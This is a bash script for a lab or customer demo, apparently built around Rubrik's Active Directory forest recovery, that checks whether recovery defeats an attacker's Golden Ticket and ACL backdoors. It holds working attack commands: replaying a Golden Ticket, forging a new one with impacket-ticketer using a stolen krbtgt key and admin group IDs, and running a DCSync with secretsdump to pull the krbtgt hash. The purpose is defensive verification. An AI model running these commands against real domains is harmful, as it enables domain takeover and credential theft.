#!/bin/bash
#
# Verify Recovery (Post-ADFR)
# Proves that the pre-ADFR Golden Ticket and krbtgt hash no longer work.
# Rubrik AD Forest Recovery performs a double krbtgt reset - the old key
# that signed the forged ticket no longer exists in the DC.
#
# v2: adds Test 3 - checks whether ACL-based persistence planted BEFORE
# the backup (Phase 4) rode back inside the restore. This is the
# "recovery point selection" moment.
#
# For authorized OASIS lab / customer demo use only.
#

set -u

YELLOW='\033[1;33m'
GREEN='\033[0;32m'
CYAN='\033[0;36m'
RED='\033[0;31m'
WHITE='\033[1;37m'
BOLD='\033[1m'
NC='\033[0m'

: "${DOMAIN:=zaffrefashiongroup.com}"
: "${NETBIOS_DOMAIN:=ZAFFREFASHION}"
: "${DC_IP:=10.0.2.31}"
: "${DC_FQDN:=ZF-DC1.zaffrefashiongroup.com}"
: "${FOOTHOLD_USER:=sally.clickall}"
: "${FOOTHOLD_PASS:=P@ssw0rd}"
: "${LOOT_DIR:=$(pwd)/loot}"

SAVE_DIR="$LOOT_DIR/pre-adfr-snapshot"
SAVED_TICKET="$SAVE_DIR/sally.clickall-PRE-ADFR.ccache"
SAVED_KRBTGT="$SAVE_DIR/krbtgt-PRE-ADFR.txt"
ACL_STATE="$LOOT_DIR/acl-persistence.txt"
SVC_CREDS="$LOOT_DIR/svc_sql-creds.txt"
BASE_DN="DC=$(echo "$DOMAIN" | sed 's/\./,DC=/g')"
ADMINSDHOLDER_DN="CN=AdminSDHolder,CN=System,$BASE_DN"

echo -e "${GREEN}==================================================${NC}"
echo -e "${GREEN}  Verify Recovery (Post-ADFR)${NC}"
echo -e "${GREEN}==================================================${NC}"
echo ""

# --- Sanity checks ---
if [[ ! -f "$SAVED_TICKET" ]] || [[ ! -f "$SAVED_KRBTGT" ]]; then
    echo -e "${RED}[!] Pre-ADFR state not found in $SAVE_DIR${NC}"
    echo -e "${RED}    You need to run menu option 's' (Save pre-ADFR state)${NC}"
    echo -e "${RED}    BEFORE running ADFR. If you already ran ADFR without${NC}"
    echo -e "${RED}    saving, the proof is lost - you'll need to run the${NC}"
    echo -e "${RED}    attack chain again, save state, then re-run ADFR.${NC}"
    exit 1
fi

echo -e "${CYAN}  Purpose:${NC}"
echo -e "  This test uses the ${YELLOW}pre-ADFR${NC} Golden Ticket and krbtgt key"
echo -e "  saved before recovery. If ADFR did its job, both should now fail"
echo -e "  because the DC's krbtgt key was rotated twice during recovery."
echo ""
echo -e "${CYAN}  Saved state:${NC}"
echo -e "    Ticket:  $SAVED_TICKET"
echo -e "    krbtgt:  $SAVED_KRBTGT"
if [[ -f "$SAVE_DIR/saved-at.txt" ]]; then
    echo -e "    Saved:   $(cat $SAVE_DIR/saved-at.txt)"
fi
echo ""
read -p "Press Enter to run Test 1: replay the pre-ADFR Golden Ticket..."

# ==========================================================================
# TEST 1: Use the saved pre-ADFR ticket directly
# ==========================================================================
echo ""
echo -e "${YELLOW}[*] Command:${NC}   ${WHITE}impacket-smbclient (pre-ADFR ticket replay)${NC}"
echo -e "    ${CYAN}Purpose:${NC}   Try to list DC shares using the saved pre-ADFR ticket"
echo -e "    ${CYAN}Auth:${NC}      Kerberos, no password"
echo -e "    ${CYAN}Ticket:${NC}    $SAVED_TICKET"
echo -e "    ${CYAN}Target:${NC}    $DC_FQDN"
echo -e "    ${CYAN}Expected:${NC}  ${RED}Kerberos error${NC} (KRB_AP_ERR_MODIFIED or BAD_INTEGRITY)"
echo ""
sleep 1

export KRB5CCNAME="$SAVED_TICKET"

# Try to list shares - this was the exact command that worked pre-ADFR
TEST1_OUTPUT=$(impacket-smbclient -k -no-pass "$FOOTHOLD_USER@$DC_FQDN" -dc-ip "$DC_IP" <<< "shares
exit" 2>&1)
echo "$TEST1_OUTPUT" | head -15

echo ""
if echo "$TEST1_OUTPUT" | grep -qiE 'KRB_AP_ERR|LOGON_FAILURE|BAD_INTEGRITY|MODIFIED|NOT_FOUND|access denied'; then
    echo -e "${GREEN}==================================================================${NC}"
    echo -e "${GREEN}${BOLD}                    TEST 1: TICKET DEAD${NC}"
    echo -e "${GREEN}==================================================================${NC}"
    echo ""
    echo -e "  The DC rejected the pre-ADFR ticket. The Kerberos error"
    echo -e "  above indicates the signature on our forged ticket no longer"
    echo -e "  validates - because krbtgt's key was rotated twice by ADFR."
    echo ""
    echo -e "  ${WHITE}This is the entire point of forest recovery:${NC} not just"
    echo -e "  restoring VMs, but ${WHITE}cryptographically invalidating${NC} every"
    echo -e "  forged credential the attacker generated during dwell time."
elif echo "$TEST1_OUTPUT" | grep -qE '^ADMIN\$|^C\$|SYSVOL'; then
    echo -e "${RED}==================================================================${NC}"
    echo -e "${RED}${BOLD}          TEST 1 UNEXPECTED: Ticket still works${NC}"
    echo -e "${RED}==================================================================${NC}"
    echo ""
    echo -e "  ${RED}The pre-ADFR ticket returned share listings. This suggests${NC}"
    echo -e "  ${RED}ADFR did not complete the krbtgt double reset, OR the${NC}"
    echo -e "  ${RED}restored DC is not the recovery target.${NC}"
    echo ""
    echo -e "  ${YELLOW}Troubleshooting:${NC}"
    echo -e "    - Confirm ADFR completed successfully in Rubrik UI"
    echo -e "    - Confirm you're pointed at the recovered DC ($DC_IP)"
    echo -e "    - Check ADFR logs for krbtgt reset confirmation"
else
    echo ""
    echo -e "${YELLOW}[!] Unexpected output. Review above.${NC}"
fi

echo ""
read -p "Press Enter to run Test 2: forge a NEW ticket with the pre-ADFR krbtgt..."

# ==========================================================================
# TEST 2: Forge a NEW ticket with the saved pre-ADFR krbtgt hash
# ==========================================================================
echo ""
echo -e "${YELLOW}[*] Command:${NC}   ${WHITE}impacket-ticketer (fresh forge with OLD key)${NC}"
echo -e "    ${CYAN}Purpose:${NC}   Simulate attacker forging a new ticket with the"
echo -e "               krbtgt hash they exfiltrated pre-ADFR"
echo -e "    ${CYAN}Signing key:${NC} Pre-ADFR krbtgt AES-256"
echo -e "    ${CYAN}Impersonate:${NC} $FOOTHOLD_USER"
echo -e "    ${CYAN}Test:${NC}      Try the fresh ticket against the recovered DC"
echo -e "    ${CYAN}Expected:${NC}  ${RED}Kerberos error${NC} - the old key no longer validates"
echo ""
sleep 1

echo -e "${CYAN}  This simulates an attacker who stole krbtgt weeks ago and${NC}"
echo -e "${CYAN}  saved it on their own infrastructure. Can they still use it?${NC}"
echo ""

# Load the saved krbtgt hash
source "$SAVED_KRBTGT"
aes256="${aes256%$'\r'}"; domain_sid="${domain_sid%$'\r'}"; sally_rid="${sally_rid%$'\r'}"

if [[ -z "${aes256:-}" ]] || [[ -z "${domain_sid:-}" ]] || [[ -z "${sally_rid:-}" ]]; then
    echo -e "${RED}[!] Saved krbtgt file incomplete. Skipping Test 2.${NC}"
    exit 1
fi

# Forge a fresh ticket signed with the OLD krbtgt key
cd "$SAVE_DIR"
rm -f "sally-fresh-forge.ccache"

impacket-ticketer \
    -aesKey "$aes256" \
    -domain-sid "$domain_sid" \
    -domain "$DOMAIN" \
    -user-id "$sally_rid" \
    -groups "512,513,518,519,520" \
    -duration 3650 \
    "$FOOTHOLD_USER" 2>&1 | tail -8

# Rename the output
if [[ -f "$SAVE_DIR/${FOOTHOLD_USER}.ccache" ]]; then
    mv "$SAVE_DIR/${FOOTHOLD_USER}.ccache" "$SAVE_DIR/sally-fresh-forge.ccache"
fi

# Try to use the freshly-forged (but signed-with-old-key) ticket
export KRB5CCNAME="$SAVE_DIR/sally-fresh-forge.ccache"

echo ""
echo -e "${YELLOW}[*] Attempting to use freshly-forged ticket against post-ADFR DC${NC}"
sleep 1
echo ""

TEST2_OUTPUT=$(impacket-smbclient -k -no-pass "$FOOTHOLD_USER@$DC_FQDN" -dc-ip "$DC_IP" <<< "shares
exit" 2>&1)
echo "$TEST2_OUTPUT" | head -15

echo ""
if echo "$TEST2_OUTPUT" | grep -qiE 'KRB_AP_ERR|LOGON_FAILURE|BAD_INTEGRITY|MODIFIED|NOT_FOUND|access denied'; then
    echo -e "${GREEN}==================================================================${NC}"
    echo -e "${GREEN}${BOLD}                 TEST 2: FORGED KEY DEAD${NC}"
    echo -e "${GREEN}==================================================================${NC}"
    echo ""
    echo -e "  Even a ${WHITE}freshly forged ticket${NC} signed with the pre-ADFR"
    echo -e "  krbtgt key is rejected. The old key is cryptographic garbage."
    echo ""
    echo -e "  Real-world implication: if an attacker exfiltrated krbtgt"
    echo -e "  three months ago and has been quietly using it, ADFR kills"
    echo -e "  their access ${WHITE}instantly${NC} - regardless of what they've"
    echo -e "  stored on their side."
elif echo "$TEST2_OUTPUT" | grep -qE '^ADMIN\$|^C\$|SYSVOL'; then
    echo -e "${RED}==================================================================${NC}"
    echo -e "${RED}${BOLD}      TEST 2 UNEXPECTED: Forged key still works${NC}"
    echo -e "${RED}==================================================================${NC}"
    echo ""
    echo -e "  ${RED}ADFR did not rotate krbtgt properly. Escalate to Rubrik.${NC}"
fi

unset KRB5CCNAME

# ==========================================================================
# TEST 3: Did the ACL backdoor ride back in the restore?
# ==========================================================================
echo ""
read -p "Press Enter to run Test 3: did the ACL backdoor survive recovery?..."

echo ""
echo -e "${YELLOW}[*] Test 3:${NC}    ${WHITE}ACL-based persistence (planted in Phase 4)${NC}"
echo ""

if [[ ! -f "$ACL_STATE" ]]; then
    echo -e "${YELLOW}[!] No $ACL_STATE found - Phase 4 was not run. Skipping Test 3.${NC}"
else
    source "$ACL_STATE"
    WRITER="${writer:-svc_sql}"   # account the ACL change is attributed to
    echo -e "  Phase 4 planted two backdoors as ${BOLD}ACL entries${NC} - not group"
    echo -e "  memberships, not files, not processes. Just directory permissions:"
    echo -e "    ${CYAN}A.${NC} $FOOTHOLD_USER FullControl on AdminSDHolder"
    echo -e "    ${CYAN}B.${NC} $FOOTHOLD_USER DCSync rights on the domain root"
    echo -e "  Planted at: $(grep '^planted_at' "$ACL_STATE" | cut -d= -f2)"
    echo -e "  Written by: ${BOLD}$WRITER${NC} (this is who Rubrik's activity log attributes it to)"
    echo ""
    echo -e "  ${CYAN}If the recovery point predates the plant, both are gone.${NC}"
    echo -e "  ${CYAN}If the attacker dwelled before the backup was taken - the${NC}"
    echo -e "  ${CYAN}realistic case - the restore just re-imported their backdoor.${NC}"
    echo ""
    read -p "Press Enter to check whether Sally can still DCSync..."

    # Sally's password is unaffected by ADFR - if her ACL rights survived,
    # this DCSync attempt as a plain domain user will succeed.
    echo ""
    echo -e "${YELLOW}[*] Command:${NC}   ${WHITE}impacket-secretsdump -just-dc-user krbtgt (as $FOOTHOLD_USER)${NC}"
    echo -e "    ${CYAN}Auth:${NC}      $FOOTHOLD_USER - still a plain user, still no groups"
    echo ""
    sleep 1

    TEST3_OUTPUT=$(impacket-secretsdump -just-dc-user "$NETBIOS_DOMAIN/krbtgt" \
        "$NETBIOS_DOMAIN/$FOOTHOLD_USER:$FOOTHOLD_PASS@$DC_FQDN" \
        -dc-ip "$DC_IP" 2>&1 | grep -E 'krbtgt|error|Error|denied' | head -6)
    echo "$TEST3_OUTPUT"

    echo ""
    if echo "$TEST3_OUTPUT" | grep -qE 'krbtgt:[0-9]+:[a-f0-9]{32}'; then
        echo -e "${RED}==================================================================${NC}"
        echo -e "${RED}${BOLD}      TEST 3: BACKDOOR SURVIVED THE RESTORE${NC}"
        echo -e "${RED}==================================================================${NC}"
        echo ""
        echo -e "  krbtgt was rotated twice. Every forged ticket is dead."
        echo -e "  And a ${BOLD}plain domain user${NC} just pulled the ${BOLD}new${NC} krbtgt hash."
        echo ""
        echo -e "  The recovery point was ${WHITE}after${NC} the backdoor was planted,"
        echo -e "  so the restore re-imported it. Recovery restored the forest"
        echo -e "  ${RED}${BOLD}and the attacker's keys to it.${NC}"
        echo ""
        echo -e "  ${WHITE}${BOLD}This is the dwell-time problem, made physical:${NC}"
        echo -e "  the backdoor was older than the recovery point you picked,"
        echo -e "  so the restore re-imported it. A timestamp alone can't tell"
        echo -e "  you that - the change log can."
        echo ""
        echo -e "  ${CYAN}What answers this:${NC}"
        echo -e "    ${GREEN}▸${NC} Rubrik's immutable activity log - every AD change captured"
        echo -e "      from the application stream, not the Windows event logs an"
        echo -e "      attacker with DA can selectively scrub. This ACL change is"
        echo -e "      right there, attributed to ${BOLD}$WRITER${NC}, with a timestamp."
        echo -e "    ${GREEN}▸${NC} Classify it as attacker-made, pick a recovery point ${BOLD}before${NC}"
        echo -e "      it, re-run ADFR - and the backdoor is gone. Legitimate"
        echo -e "      changes after the point roll forward, minus the flagged ones."
        echo -e "    ${GREEN}▸${NC} Note: anomaly detection won't flag a single ACL write -"
        echo -e "      it's built for mass-change events (the ransomware phase)."
        echo -e "      The activity log is the control that catches this one."
    else
        echo -e "${GREEN}==================================================================${NC}"
        echo -e "${GREEN}${BOLD}      TEST 3: BACKDOOR ABSENT (clean point predates plant)${NC}"
        echo -e "${GREEN}==================================================================${NC}"
        echo ""
        echo -e "  Sally can no longer DCSync - the recovery point predates the"
        echo -e "  ACL backdoor, so ADFR cleared it along with everything else"
        echo -e "  the attacker did after that point."
        echo ""
        echo -e "  ${WHITE}${BOLD}Why this was evidence, not luck:${NC} the activity log showed"
        echo -e "  the exact ACL change - $WRITER, timestamped. That is how the"
        echo -e "  recovery point was chosen. Without that visibility you'd have"
        echo -e "  grabbed the latest backup, which contains the backdoor, and"
        echo -e "  Test 3 would have gone the other way."
        echo ""
        echo -e "  ${CYAN}Note:${NC} anomaly detection won't flag a single ACL write -"
        echo -e "  it catches mass-change events. The immutable activity log is"
        echo -e "  the control that caught this, attributed to $WRITER."
    fi
fi

# ==========================================================================
# SUMMARY
# ==========================================================================
echo ""
echo -e "${GREEN}==================================================================${NC}"
echo -e "${GREEN}${BOLD}            RECOVERY VERIFICATION COMPLETE${NC}"
echo -e "${GREEN}==================================================================${NC}"
echo ""
echo -e "${CYAN}  What ADFR did:${NC}"
echo -e "    ${GREEN}▸${NC} Restored AD to a clean point in time"
echo -e "    ${GREEN}▸${NC} Rotated krbtgt password twice (invalidates forged tickets)"
echo -e "    ${GREEN}▸${NC} Brought the forest back online in an IRE first"
echo ""
echo -e "${YELLOW}  What ADFR does NOT do (important customer talking point):${NC}"
echo -e "    ${YELLOW}▸${NC} Fix the underlying misconfigurations that let the attack succeed"
echo -e "    ${YELLOW}▸${NC} Change svc_sql's password or reduce its privileges"
echo -e "    ${YELLOW}▸${NC} Remove persistence that predates the chosen recovery point"
echo -e "    ${YELLOW}▸${NC} Prevent the same attack chain from working again"
echo ""
echo -e "${CYAN}  If you re-ran the attack chain right now (1 -> 2 -> 3):${NC}"
echo -e "    ${YELLOW}▸${NC} Phase 1 would succeed (svc_sql still Kerberoastable)"
echo -e "    ${YELLOW}▸${NC} Phase 2 would succeed (svc_sql still has DCSync rights)"
echo -e "    ${YELLOW}▸${NC} Phase 3 would succeed (fresh ticket, current krbtgt)"
echo ""
echo -e "  ${WHITE}The takeaway:${NC} Recovery buys you a working AD. It doesn't"
echo -e "  fix the hygiene issues, and it can't tell you by itself which"
echo -e "  point in time is clean. This is why Rubrik ships ISPM + IOE"
echo -e "  scanning, anomaly detection, and an immutable audit trail of"
echo -e "  AD changes - to surface misconfigurations continuously and to"
echo -e "  make recovery-point selection an ${WHITE}evidence-based decision${NC},"
echo -e "  not a guess."
echo ""
